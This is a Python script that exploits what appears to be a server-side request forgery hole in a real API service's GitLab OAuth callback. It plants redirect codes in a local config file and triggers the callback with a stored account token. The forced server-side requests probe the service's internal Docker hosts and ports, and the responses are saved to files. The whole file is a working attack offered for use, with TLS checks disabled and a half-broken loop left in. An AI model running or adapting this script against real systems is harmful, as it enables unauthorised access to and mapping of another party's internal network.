import json,ssl,urllib.request,urllib.error,urllib.parse,time,random,re,sys,os,threading,html
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPSHandler(context=CTX))
BASE="https://api.eu.apidog.com"; CFG="/root/oob82597.json"
acct=json.load(open("/root/eu_acct.json")); TOK=acct["token"]; DEV=acct["dev"]
UID=353057; TEAM=19777; PREFIX="i85414b_"
def load():
    for _ in range(6):
        try: return json.load(open(CFG))
        except Exception: time.sleep(0.2)
    return {"codes":{}}
def merge(targets):
    for _ in range(10):
        try:
            cfg=load(); codes=cfg.setdefault("codes",{})
            for k,u in targets.items(): codes[PREFIX+k]={"status":302,"location":u}
            tmp=CFG+".tmp_%d"%random.randint(0,1<<30)
            json.dump(cfg,open(tmp,"w")); os.replace(tmp,CFG); return True
        except Exception: time.sleep(0.3)
    return False
def trigger(key,timeout=40):
    nonce=str(int(time.time()*1000))+str(random.randint(0,9999))
    state="0_gitlab_%d_0_organization_%d_%s_AutoImport"%(UID,TEAM,nonce)
    path="/api/v1/projects/git-connections/gitlab-callback?"+urllib.parse.urlencode({"code":PREFIX+key,"state":state})
    h={"Accept":"text/html","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Version":"2.8.57","Authorization":TOK}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    t=time.time()
    try:
        with OP.open(r,timeout=timeout) as x: s=x.status; b=x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: s=e.code; b=e.read().decode('utf-8','replace')
    except Exception as e: return {"http":-1,"err":repr(e),"dt":round(time.time()-t,1)}
    bt=html.unescape(b); m=re.search(r'[?&]error=([^&#"\s]*)',bt)
    err=urllib.parse.unquote(m.group(1)) if m else None
    return {"http":s,"dt":round(time.time()-t,1),"error":err,"raw":(None if err is not None else b[:300])}
def run(targets,concur=4):
    merge(targets); time.sleep(0.6)
    out={}; ts=[]
    def one(k,u):
        r=trigger(k); r["target"]=u; out[k]=r
        v=(r.get("error") or r.get("raw") or r.get("err"))
        print("[%s] %s dt=%s -> %s"%(k,u,r.get("dt"),str(v)[:220]),flush=True)
    for k,u in targets.items():
        th=threading.Thread(target=one,args=(k,u)); th.start(); ts.append(th); time.sleep(0.1)
        while sum(1 for x in ts if x.is_alive())>=concur: time.sleep(0.1)
    for th in ts: th.join()
    return out
if __name__=="__main__":
    stage=sys.argv[1] if len(sys.argv)>1 else "self"
    if stage=="self":
        t={"self":"http://example.com/","selfmain":"http://apidog_europe_main/api/v1/configs/client","h3":"http://172.18.0.3/"}
        out=run(t,2)
    elif stage=="containers":
        t={}
        i=0
        for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
            for port in [80,3000,8080,9090,6001]:
                for p in ["/","/ping","/health"]:
                    i+=1; t="c%03d"%i
                    t={}; t["c%03d"%i]=None
        # rebuild properly
        t={}; i=0
        for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
            for port in [80,3000,8080,9090,6001]:
                for p in ["/","/ping","/health"]:
                    i+=1; t["k%03d"%i]="http://%s:%d%s"%(ip,port,p)
        out=run(t,4)
    json.dump(out,open("/root/i85414/ssrf_%s.json"%stage,"w"),indent=1)
    print("SAVED",stage,len(out))
